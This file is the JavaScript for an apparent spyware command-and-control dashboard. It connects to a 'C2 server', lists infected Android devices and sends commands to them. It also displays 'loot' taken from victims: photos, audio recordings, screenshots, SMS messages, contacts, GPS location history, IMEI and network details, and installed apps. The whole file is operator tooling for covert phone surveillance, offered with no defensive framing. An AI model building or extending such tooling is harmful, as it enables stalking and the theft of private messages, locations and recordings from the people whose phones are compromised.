// Dashboard JavaScript
const socket = io();

let selectedDeviceId = null;
let devices = {};

// Initialize
document.addEventListener('DOMContentLoaded', () => {
    initializeEventListeners();
    fetchDevices();
});

// Socket.IO event handlers
socket.on('connect', () => {
    console.log('Connected to C2 server');
    updateConnectionStatus(true);
});

socket.on('disconnect', () => {
    console.log('Disconnected from C2 server');
    updateConnectionStatus(false);
});

socket.on('devices_update', (devicesData) => {
    devices = devicesData;
    renderDevices();
});

socket.on('device_online', (data) => {
    addTelemetryEntry('SYSTEM', `Device ${data.device_id} came online`, 'success');
    fetchDevices();
});

socket.on('telemetry_received', (data) => {
    const summary = JSON.stringify(data.data, null, 2).substring(0, 200);
    addTelemetryEntry(data.type.toUpperCase(), `From ${data.device_id}: ${summary}...`, 'info');
    fetchDevices();
});

socket.on('file_uploaded', (data) => {
    addTelemetryEntry('FILE', `${data.device_id} uploaded ${data.filename} (${data.category})`, 'success');
});

socket.on('command_queued', (data) => {
    addTelemetryEntry('COMMAND', `Queued for ${data.device_id}: ${data.action}`, 'warning');
});

// Initialize event listeners
function initializeEventListeners() {
    // Command buttons
    document.querySelectorAll('.cmd-btn').forEach(btn => {
        btn.addEventListener('click', () => {
            if (!selectedDeviceId) {
                alert('Please select a device first');
                return;
            }
            const action = btn.dataset.action;
            sendCommand(selectedDeviceId, action);
        });
    });

    // Clear feed button
    document.getElementById('clear-feed').addEventListener('click', () => {
        document.getElementById('telemetry-feed').innerHTML = '';
    });

    // Loot tabs
    document.querySelectorAll('.tab-btn').forEach(btn => {
        btn.addEventListener('click', () => {
            document.querySelectorAll('.tab-btn').forEach(b => b.classList.remove('active'));
            btn.classList.add('active');
            const category = btn.dataset.category;
            loadLoot(category);
        });
    });
}

// Fetch devices from API
async function fetchDevices() {
    try {
        const response = await fetch('/api/devices');
        devices = await response.json();
        renderDevices();
    } catch (error) {
        console.error('Failed to fetch devices:', error);
    }
}

// Render devices list
function renderDevices() {
    const devicesList = document.getElementById('devices-list');
    const deviceCount = document.getElementById('device-count');
    
    const deviceIds = Object.keys(devices);
    deviceCount.textContent = `${deviceIds.length} Device${deviceIds.length !== 1 ? 's' : ''}`;
    
    if (deviceIds.length === 0) {
        devicesList.innerHTML = '<p class="empty-state">No devices connected</p>';
        return;
    }
    
    devicesList.innerHTML = deviceIds.map(deviceId => {
        const device = devices[deviceId];
        const isSelected = deviceId === selectedDeviceId;
        
        return `
            <div class="device-card ${isSelected ? 'selected' : ''}" data-device-id="${deviceId}">
                <div class="device-id">${deviceId}</div>
                <div class="device-meta">
                    Last seen: ${formatTimestamp(device.last_seen)}<br>
                    Status: ${device.status || 'unknown'}
                </div>
            </div>
        `;
    }).join('');
    
    // Add click handlers
    document.querySelectorAll('.device-card').forEach(card => {
        card.addEventListener('click', () => {
            selectDevice(card.dataset.deviceId);
        });
    });
}

// Select device
function selectDevice(deviceId) {
    selectedDeviceId = deviceId;
    document.getElementById('selected-device-id').textContent = deviceId;
    renderDevices();
}

// Send command to device
async function sendCommand(deviceId, action) {
    try {
        const response = await fetch('/api/command', {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({ device_id: deviceId, action: action })
        });
        
        if (response.ok) {
            addTelemetryEntry('COMMAND', `Sent to ${deviceId}: ${action}`, 'success');
        } else {
            addTelemetryEntry('ERROR', `Failed to send command: ${action}`, 'error');
        }
    } catch (error) {
        console.error('Failed to send command:', error);
        addTelemetryEntry('ERROR', `Network error: ${error.message}`, 'error');
    }
}

// Add telemetry entry to feed
function addTelemetryEntry(type, message, level = 'info') {
    const feed = document.getElementById('telemetry-feed');
    const timestamp = new Date().toLocaleTimeString();
    
    const entry = document.createElement('div');
    entry.className = 'telemetry-entry';
    entry.innerHTML = `
        <div class="telemetry-header">
            <span>[${type}]</span>
            <span>${timestamp}</span>
        </div>
        <div class="telemetry-data">${message}</div>
    `;
    
    feed.insertBefore(entry, feed.firstChild);
    
    // Limit feed to 50 entries
    while (feed.children.length > 50) {
        feed.removeChild(feed.lastChild);
    }
}

// Update connection status
function updateConnectionStatus(connected) {
    const statusBadge = document.getElementById('connection-status');
    if (connected) {
        statusBadge.textContent = 'ONLINE';
        statusBadge.className = 'badge badge-success';
    } else {
        statusBadge.textContent = 'OFFLINE';
        statusBadge.className = 'badge';
    }
}

// Format timestamp
function formatTimestamp(timestamp) {
    if (!timestamp) return 'Never';
    const date = new Date(timestamp);
    return date.toLocaleString();
}

// Load loot for a category
async function loadLoot(category) {
    const lootContent = document.getElementById('loot-content');
    lootContent.innerHTML = '<p class="empty-state">Loading...</p>';
    
    try {
        const response = await fetch(`/api/loot/${category}`);
        const files = await response.json();
        
        if (files.length === 0) {
            lootContent.innerHTML = '<p class="empty-state">No files in this category</p>';
            return;
        }
        
        // Render based on category
        if (category === 'photos') {
            lootContent.innerHTML = `
                <div class="photo-grid">
                    ${files.map(file => `
                        <div class="photo-card">
                            <img src="${file.url}" alt="Photo" onclick="window.open('${file.url}', '_blank')">
                            <div class="photo-info">
                                <span class="photo-size">${formatFileSize(file.size)}</span>
                                <span class="photo-date">${formatTimestamp(file.timestamp)}</span>
                            </div>
                        </div>
                    `).join('')}
                </div>
            `;
        } else if (category === 'audio') {
            lootContent.innerHTML = files.map(file => `
                <div class="loot-item">
                    <audio controls src="${file.url}"></audio>
                    <div class="loot-meta">
                        <strong>${file.filename}</strong><br>
                        ${formatFileSize(file.size)} - ${formatTimestamp(file.timestamp)}
                    </div>
                </div>
            `).join('');
        } else if (category === 'screenshots') {
            lootContent.innerHTML = `
                <div class="photo-grid">
                    ${files.map(file => `
                        <div class="photo-card">
                            <img src="${file.url}" alt="Screenshot" onclick="window.open('${file.url}', '_blank')">
                            <div class="photo-info">
                                <span class="photo-size">${formatFileSize(file.size)}</span>
                                <span class="photo-date">${formatTimestamp(file.timestamp)}</span>
                            </div>
                        </div>
                    `).join('')}
                </div>
            `;
        } else if (category === 'sms') {
            // Parse and display SMS messages
            loadSMSMessages(files);
        } else if (category === 'contacts') {
            // Parse and display contacts
            loadContacts(files);
        } else if (category === 'logs') {
            // Parse and display logs
            loadLogs(files);
        } else if (category === 'gps') {
            // Parse and display GPS locations
            loadGPS(files);
        } else {
            // JSON files (gps, calls, logs)
            lootContent.innerHTML = files.map(file => `
                <div class="loot-item">
                    <a href="${file.url}" target="_blank">${file.filename}</a><br>
                    ${formatFileSize(file.size)} - ${formatTimestamp(file.timestamp)}
                </div>
            `).join('');
        }
        
    } catch (error) {
        console.error('Failed to load loot:', error);
        lootContent.innerHTML = '<p class="empty-state">Failed to load files</p>';
    }
}

// Load and display SMS messages
async function loadSMSMessages(files) {
    const lootContent = document.getElementById('loot-content');
    const allMessages = [];
    
    // Fetch all SMS JSON files
    for (const file of files) {
        try {
            const response = await fetch(file.url);
            const data = await response.json();
            if (data.messages) {
                allMessages.push(...data.messages.map(msg => ({
                    ...msg,
                    timestamp: file.timestamp
                })));
            }
        } catch (e) {
            console.error('Failed to parse SMS file:', e);
        }
    }
    
    if (allMessages.length === 0) {
        lootContent.innerHTML = '<p class="empty-state">No SMS messages</p>';
        return;
    }
    
    // Sort by date descending
    allMessages.sort((a, b) => b.date - a.date);
    
    // Display as chat threads
    lootContent.innerHTML = allMessages.map(msg => {
        const date = new Date(msg.date);
        const isInbox = msg.type === 'INBOX';
        return `
            <div class="sms-message ${isInbox ? 'inbox' : 'sent'}">
                <div class="sms-header">
                    <strong>${msg.address}</strong>
                    <span class="sms-date">${date.toLocaleString()}</span>
                </div>
                <div class="sms-body">${escapeHtml(msg.body)}</div>
                <div class="sms-meta">${isInbox ? '📥 Received' : '📤 Sent'} ${msg.read ? '✓' : '✗ Unread'}</div>
            </div>
        `;
    }).join('');
}

// Load and display contacts
async function loadContacts(files) {
    const lootContent = document.getElementById('loot-content');
    const allContacts = [];
    
    // Fetch all contacts JSON files
    for (const file of files) {
        try {
            const response = await fetch(file.url);
            const data = await response.json();
            if (data.contacts) {
                allContacts.push(...data.contacts);
            }
        } catch (e) {
            console.error('Failed to parse contacts file:', e);
        }
    }
    
    if (allContacts.length === 0) {
        lootContent.innerHTML = '<p class="empty-state">No contacts</p>';
        return;
    }
    
    // Filter out contacts without names and sort alphabetically
    const validContacts = allContacts.filter(c => c.name);
    
    // Deduplicate contacts by name and unique phone numbers
    const deduplicatedContacts = [];
    const seenNames = new Set();
    
    for (const contact of validContacts) {
        const key = contact.name.toLowerCase();
        if (!seenNames.has(key)) {
            seenNames.add(key);
            // Deduplicate phone numbers within this contact
            if (contact.phones) {
                const uniquePhones = [];
                const seenNumbers = new Set();
                for (const phone of contact.phones) {
                    if (!seenNumbers.has(phone.number)) {
                        seenNumbers.add(phone.number);
                        uniquePhones.push(phone);
                    }
                }
                contact.phones = uniquePhones;
            }
            deduplicatedContacts.push(contact);
        }
    }
    
    deduplicatedContacts.sort((a, b) => (a.name || '').localeCompare(b.name || ''));
    
    // Display as contact list
    lootContent.innerHTML = deduplicatedContacts.map(contact => {
        const phones = contact.phones || [];
        return `
            <div class="contact-card">
                <div class="contact-name">👤 ${escapeHtml(contact.name || 'Unknown')}</div>
                ${phones.map(phone => `
                    <div class="contact-phone">
                        📱 ${escapeHtml(phone.number)} 
                        <span class="phone-type">(${phone.type})</span>
                    </div>
                `).join('')}
                ${contact.emails ? contact.emails.map(email => `
                    <div class="contact-email">
                        ✉️ ${escapeHtml(email.address)}
                    </div>
                `).join('') : ''}
            </div>
        `;
    }).join('');
}

// Load and display GPS locations
async function loadGPS(files) {
    const lootContent = document.getElementById('loot-content');
    const allLocations = [];
    
    // Fetch all GPS JSON files
    for (const file of files) {
        try {
            const response = await fetch(file.url);
            const data = await response.json();
            allLocations.push({
                ...data,
                filename: file.filename,
                fileTimestamp: file.timestamp
            });
        } catch (e) {
            console.error('Failed to parse GPS file:', e);
        }
    }
    
    if (allLocations.length === 0) {
        lootContent.innerHTML = '<p class="empty-state">No GPS locations recorded</p>';
        return;
    }
    
    // Sort by timestamp descending (newest first)
    allLocations.sort((a, b) => (b.location_time || b.timestamp) - (a.location_time || a.timestamp));
    
    // Display locations
    let html = '<div class="gps-container">';
    
    // Latest location (highlighted)
    const latest = allLocations[0];
    const latestDate = new Date(latest.location_time || latest.timestamp);
    const googleMapsUrl = `https://www.google.com/maps?q=${latest.latitude},${latest.longitude}`;
    
    html += `
        <div class="gps-latest">
            <h3>📍 Current Location</h3>
            <div class="gps-card highlight">
                <div class="gps-map-embed">
                    <iframe 
                        width="100%" 
                        height="400" 
                        frameborder="0" 
                        style="border:0; border-radius: 8px;" 
                        src="https://www.google.com/maps?q=${latest.latitude},${latest.longitude}&output=embed&z=15"
                        allowfullscreen>
                    </iframe>
                </div>
                <div class="gps-coords">
                    <strong>Lat:</strong> ${latest.latitude.toFixed(6)}<br>
                    <strong>Lng:</strong> ${latest.longitude.toFixed(6)}
                </div>
                <div class="gps-details">
                    <div class="gps-row"><strong>Altitude:</strong> ${latest.altitude ? latest.altitude.toFixed(1) + ' m' : 'Unknown'}</div>
                    <div class="gps-row"><strong>Accuracy:</strong> ${latest.accuracy ? latest.accuracy.toFixed(1) + ' m' : 'Unknown'}</div>
                    <div class="gps-row"><strong>Speed:</strong> ${latest.speed ? (latest.speed * 3.6).toFixed(1) + ' km/h' : '0 km/h'}</div>
                    <div class="gps-row"><strong>Provider:</strong> ${latest.provider}</div>
                    <div class="gps-row"><strong>Time:</strong> ${latestDate.toLocaleString()}</div>
                </div>
                <a href="${googleMapsUrl}" target="_blank" class="gps-link">🗺️ Open in Google Maps (Full Screen)</a>
            </div>
        </div>
    `;
    
    // Location history
    if (allLocations.length > 1) {
        html += `
            <div class="gps-history">
                <h3>📌 Location History (${allLocations.length - 1} previous)</h3>
        `;
        
        for (let i = 1; i < Math.min(allLocations.length, 21); i++) {
            const loc = allLocations[i];
            const date = new Date(loc.location_time || loc.timestamp);
            const mapsUrl = `https://www.google.com/maps?q=${loc.latitude},${loc.longitude}`;
            
            html += `
                <div class="gps-card">
                    <div class="gps-mini">
                        <strong>${loc.latitude.toFixed(6)}, ${loc.longitude.toFixed(6)}</strong>
                        <span class="gps-time">${date.toLocaleString()}</span>
                    </div>
                    <div class="gps-meta">
                        ${loc.provider} • ${loc.accuracy ? loc.accuracy.toFixed(0) + 'm accuracy' : 'Unknown accuracy'}
                        <a href="${mapsUrl}" target="_blank">🗺️ Map</a>
                    </div>
                </div>
            `;
        }
        
        if (allLocations.length > 21) {
            html += `<div class="gps-meta" style="text-align: center; padding: 15px;">... and ${allLocations.length - 21} more locations</div>`;
        }
        
        html += '</div>';
    }
    
    html += '</div>';
    lootContent.innerHTML = html;
}

// Load and display logs
async function loadLogs(files) {
    const lootContent = document.getElementById('loot-content');
    const logsByType = {
        deviceinfo: [],
        battery: [],
        wifi: [],
        installedapps: [],
        accounts: [],
        files: []
    };
    
    // Fetch all log files and categorize by type
    for (const file of files) {
        try {
            const response = await fetch(file.url);
            const data = await response.json();
            const type = data.type || file.filename.split('_')[1]; // Extract type from filename
            
            if (logsByType[type]) {
                logsByType[type].push({
                    ...data,
                    filename: file.filename,
                    fileTimestamp: file.timestamp
                });
            }
        } catch (e) {
            console.error('Failed to parse log file:', e);
        }
    }
    
    let html = '<div class="logs-container">';
    
    // Device Info
    if (logsByType.deviceinfo.length > 0) {
        const latest = logsByType.deviceinfo[logsByType.deviceinfo.length - 1];
        html += `
            <div class="log-section">
                <h3>📱 Device Information</h3>
                <div class="log-card">
                    <div class="log-row"><strong>Brand:</strong> ${latest.brand} ${latest.manufacturer}</div>
                    <div class="log-row"><strong>Model:</strong> ${latest.model} (${latest.device})</div>
                    <div class="log-row"><strong>Phone:</strong> ${latest.phone_number || 'Unknown'}</div>
                    <div class="log-row"><strong>Android:</strong> ${latest.android_version} (SDK ${latest.sdk_int})</div>
                    <div class="log-row"><strong>Security Patch:</strong> ${latest.security_patch}</div>
                    <div class="log-row"><strong>SIM Operator:</strong> ${latest.sim_operator} (${latest.sim_country})</div>
                    <div class="log-row"><strong>Network:</strong> ${latest.network_type} - ${latest.phone_type}</div>
                    <div class="log-row"><strong>IMEI:</strong> ${latest.imei}</div>
                    <div class="log-meta">Last updated: ${formatTimestamp(latest.fileTimestamp)}</div>
                </div>
            </div>
        `;
    }
    
    // Battery Status
    if (logsByType.battery.length > 0) {
        const latest = logsByType.battery[logsByType.battery.length - 1];
        const batteryIcon = latest.level_percent > 80 ? '🔋' : latest.level_percent > 20 ? '🔋' : '🪫';
        const chargeIcon = latest.is_charging ? '⚡' : '';
        html += `
            <div class="log-section">
                <h3>${batteryIcon} Battery Status ${chargeIcon}</h3>
                <div class="log-card">
                    <div class="log-row"><strong>Level:</strong> ${latest.level_percent}%</div>
                    <div class="log-row"><strong>Status:</strong> ${latest.status} ${latest.is_charging ? '(Charging)' : ''}</div>
                    <div class="log-row"><strong>Health:</strong> ${latest.health}</div>
                    <div class="log-row"><strong>Temperature:</strong> ${latest.temperature_celsius}°C</div>
                    <div class="log-row"><strong>Voltage:</strong> ${latest.voltage_mv} mV</div>
                    <div class="log-row"><strong>Charge Type:</strong> ${latest.ac_charge ? 'AC' : latest.usb_charge ? 'USB' : 'Not Charging'}</div>
                    <div class="log-meta">Last updated: ${formatTimestamp(latest.fileTimestamp)}</div>
                </div>
            </div>
        `;
    }
    
    // WiFi Status
    if (logsByType.wifi.length > 0) {
        const latest = logsByType.wifi[logsByType.wifi.length - 1];
        html += `
            <div class="log-section">
                <h3>📶 WiFi Status</h3>
                <div class="log-card">
                    <div class="log-row"><strong>Connected SSID:</strong> ${latest.connected_ssid}</div>
                    <div class="log-row"><strong>Signal Strength:</strong> ${latest.connected_rssi} dBm</div>
                    <div class="log-row"><strong>Link Speed:</strong> ${latest.link_speed} Mbps</div>
                    <div class="log-row"><strong>Frequency:</strong> ${latest.frequency} MHz</div>
                    <div class="log-row"><strong>IP Address:</strong> ${latest.ip_address}</div>
                    <div class="log-row"><strong>MAC Address:</strong> ${latest.mac_address}</div>
                    <div class="log-row"><strong>Nearby Networks:</strong> ${latest.scan_count || 0} scanned</div>
                    <div class="log-meta">Last updated: ${formatTimestamp(latest.fileTimestamp)}</div>
                </div>
            </div>
        `;
    }
    
    // Installed Apps
    if (logsByType.installedapps.length > 0) {
        const latest = logsByType.installedapps[logsByType.installedapps.length - 1];
        const apps = latest.apps || [];
        const userApps = apps.filter(a => !a.is_system);
        const systemApps = apps.filter(a => a.is_system);
        
        html += `
            <div class="log-section">
                <h3>📦 Installed Apps (${apps.length} total)</h3>
                <div class="log-card">
                    <h4>User Apps (${userApps.length})</h4>
                    ${userApps.slice(0, 20).map(app => `
                        <div class="app-item">
                            <strong>${escapeHtml(app.app_name)}</strong>
                            <div class="app-details">${app.package_name} v${app.version_name}</div>
                        </div>
                    `).join('')}
                    ${userApps.length > 20 ? `<div class="log-meta">... and ${userApps.length - 20} more</div>` : ''}
                    
                    <h4 style="margin-top: 15px;">System Apps (${systemApps.length})</h4>
                    <div class="log-meta">Click to download full JSON for complete list</div>
                    <div class="log-meta">Last updated: ${formatTimestamp(latest.fileTimestamp)}</div>
                </div>
            </div>
        `;
    }
    
    html += '</div>';
    lootContent.innerHTML = html;
}

// Escape HTML to prevent XSS
function escapeHtml(text) {
    const div = document.createElement('div');
    div.textContent = text;
    return div.innerHTML;
}

// Format file size
function formatFileSize(bytes) {
    if (bytes < 1024) return bytes + ' B';
    if (bytes < 1024 * 1024) return (bytes / 1024).toFixed(1) + ' KB';
    return (bytes / (1024 * 1024)).toFixed(1) + ' MB';
}
